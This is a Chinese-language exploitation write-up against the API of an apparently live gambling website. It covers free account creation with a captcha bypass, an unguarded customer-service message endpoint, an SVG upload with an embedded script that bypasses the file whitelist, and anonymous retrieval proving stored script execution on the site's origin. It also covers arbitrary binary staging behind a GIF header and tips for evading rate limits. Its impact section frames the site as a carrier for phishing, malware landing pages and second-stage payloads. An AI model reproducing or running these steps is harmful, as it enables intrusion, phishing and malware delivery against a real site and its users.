# NewPk10 Api.Aspx ac=SendServiceMessage：免费号无闸上传 → /UserFile/ 匿名托管 + .svg 在源站执行脚本

## 0 形态
ASP.NET 单入口 `/NewPk10/Api.Aspx?ac=<动作>`；同模板多品牌多端口白标（8123/8124/8125/8126/8161/8163/8166/8169/8175/8183/8443），会员库跨端口共享。充值闸逐接口硬编码，非统一中间件 —— 缺口来源。

## 1 前置
- 出网可达 `<HOST>:<PORT>`，TLS 多为自签/IP 证书 → `curl -k`、`requests verify=False`
- 会话 = `Cid` + `User-Agent` 双因子，**全程逐字节同一条 UA**（混用 curl/python 默认 UA 立刻掉号）
- 请求间隔 ≥3s（IP 节流 + 当日注册名额）
- `ServerId` 由 `ac=GetServiceList` 或客服入口取，常见 500~530

## 2 零成本开号（无人机验证/无充值）
```
GET /NewPk10/Api.Aspx?ac=UserRegister&UserName=<USER>&UserPass=<PASS>&ConfirmPass=<PASS>
User-Agent: <固定 UA>
→ {"Status":0,"UserId":<N>,"Cid":"<Cid>","Message":"恭喜您，注册成功!"}
GET /NewPk10/Api.Aspx?ac=GetUserInfo&Cid=<Cid>
→ Category:1（正式会员）、Balance:"0.00"
```
挂了网易易盾的站点，`UserRegister` 回 `Status:5 请先完成人机验证!`，改走 `ac=UserRegisterTest&pass=<PASS>` 同样拿 Cid。

## 3 闸门对照（证明漏闸）
同一 Cid/UA：

| ac | 回显 |
|---|---|
| UserSendMessage | `{"Status":5,"Message":"该功能只对累计充值≥499的会员开放!"}` |
| UserAddFriend | `{"Status":3,"Message":"好友功能只对余额≥30的用户开放!"}` |
| SendChatRoom | `{"Status":5,"Message":"[Recharge]…"}` |
| UserSign | `{"Status":2,"Message":"…充值≥200…"}` |
| **SendServiceMessage** | **`{"Status":0,"Message":"发送成功!"}` 无闸** |

## 4 文本消息
```
GET /NewPk10/Api.Aspx?ac=SendServiceMessage&ServerId=<SERVER_ID>&UserText=<MARK>&Cid=<Cid>
→ {"Status":0,"Message":"发送成功!"}
```

## 5 上传（同接口 <REDACTED>）
```
POST /NewPk10/Api.Aspx?ac=SendServiceMessage&Cid=<Cid>&ServerId=<SERVER_ID>&UserText=<MARK>
Content-Type: <REDACTED>/form-data; boundary=----b
------b
Content-Disposition: form-data; name="file"; filename="x.svg"
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" width="300" height="80"><script>document.documentElement.setAttribute("data-exec","PWN");</script><text y="70">static</text></svg>
------b--
→ {"Status":0,"Message":"发送成功!"}
```

### 校验矩阵（实测，覆盖早期「只能托管不能执行」旧结论）
| 提交体 | 结果 |
|---|---|
| 真 PNG/JPG/GIF/BMP（合法魔数） | `Status:0`，扩展名按魔数归一 |
| `.png` 名 + `GIF89a` 魔数 | `Status:0`，存成 `.gif` |
| `GIF89a` + `<?php …` | `Status:0`，存 `.gif`，内容原样留存（IIS 不解析 PHP） |
| `.html/.htm/.js/.txt/.zip/.bin/无扩展名/.aspx` | `Status:2 无效的位图格式或不支持文件的格式。`（内嵌合法 GIF89a 也拒 = 扩展名白名单 + 魔数双检） |
| **`.svg`（`image/svg+xml`，无位图魔数）** | **`Status:0`，扩展名原样保留 `.svg`** ← 关键绕过 |
| ≤2,097,213B 任意字节流（GIF89a 外壳） | `Status:0`，回读逐字节一致 |
| 6,291,517B | HTTP「运行时错误」（maxRequestLength 上限） |

## 6 落盘路径回读
```
GET /NewPk10/Api.Aspx?ac=GetServiceRoom&ServerId=<SERVER_ID>&Page=1&Cid=<Cid>
→ RoomList[].FilePath = /UserFile/2026-11-08/<16位hex>.svg
```
服务端按 GUID 重命名，客户端 filename 被丢弃；`../` 与子目录被丢弃，恒为 `/UserFile/{YYYY-MM-DD}/{16hex}.{ext}`。`/UserFile/` 与 `/UserFile/{日期}/` 目录 403（无索引），只能按精确路径取。

## 7 匿名取回（无 Cid/Cookie）
```
GET https://<HOST>:<PORT>/UserFile/<日期>/<GUID>.svg
```
```
HTTP/2 200
content-type: image/svg+xml
content-length: 125
access-control-allow-origin: *
access-control-allow-credentials: true
（无 X-Content-Type-Options / 无 Content-Security-Policy / 无 Content-Disposition）
```

## 8 SVG 活性内容 → 源站存储型脚本执行
```
chromium --headless=new --no-sandbox --disable-gpu --ignore-certificate-errors \
  --export-dom "https://<HOST>:<PORT>/UserFile/<日期>/<GUID>.svg"
```
DOM 回显出现 `<svg … data-exec="PWN">…<text y="40">MARK-SCRIPT-RAN domain=<HOST> cookie=</text>…` → 脚本在目标源上真实执行。
无 CSP、无 nosniff、无 attachment，CT=`image/svg+xml` → 顶层导航即渲染即执行，是该站域内的任意内容托管 + 钓鱼落地页载体（URL 是合法域名下 `/UserFile/` 路径，社工可信度高）。

## 9 任意二进制暂存
`GIF89a` 头 + zip/文本/可执行任意字节（≤2MB）→ `Status:0`；回读 200 且长度/md5 与上传体逐字节一致 = 无鉴权文件暂存点。

## 10 边界
该文件仓仅属本端口：同 IP 的 8123/8169/8125/8443 同路径 404，8126 为 catch-all 首页，不是全主机共享。站群多端口需逐端口各自开号验证。

## 11 失败常见原因
| 现象 | 原因 |
|---|---|
| `Status≠0` / RoomList 空 | UA 与开号时不一致，Cid 失效 → 重开 |
| query 里带 `<` 回 500「运行时错误」 | ASP.NET Request Validation 拦 `UserText` 的 `<`；注入走上传文件体 |
| 上传 `Status:2 无效的位图格式…` | 扩展名不在白名单或魔数不合法 |
| 上传成功但取回 404 | 用了客户端文件名，必须用 `GetServiceRoom` 给的 `FilePath` |
| 429/超时 | 间隔 <3s 被节流，退避重试 |
| 大文件失败 | 超 ~2MB `maxRequestLength` |

## 12 证伪条件
任一成立即结论不成立：匿名 GET 该文件返回 302/403/登录页；导航 `.svg` 时 CT 变 `text/plain`/`octet-stream` 且脚本不执行；上传 `.svg` 回 `Status≠0`；`GetServiceRoom` 读不回。实测四项全反（200 + image/svg+xml + DOM 出现脚本效果 + Status:0）。

## 13 影响面
目标博彩站域内任意内容托管（可信域名 URL）+ `.svg` 存储型脚本执行 → 钓鱼/挂马落地页；无闸客服投递载体；匿名文件暂存（二阶段载荷、绕过图片白名单网关）；与 `ac=SubmitOpinion` 等无闸点叠加形成多通道投递面。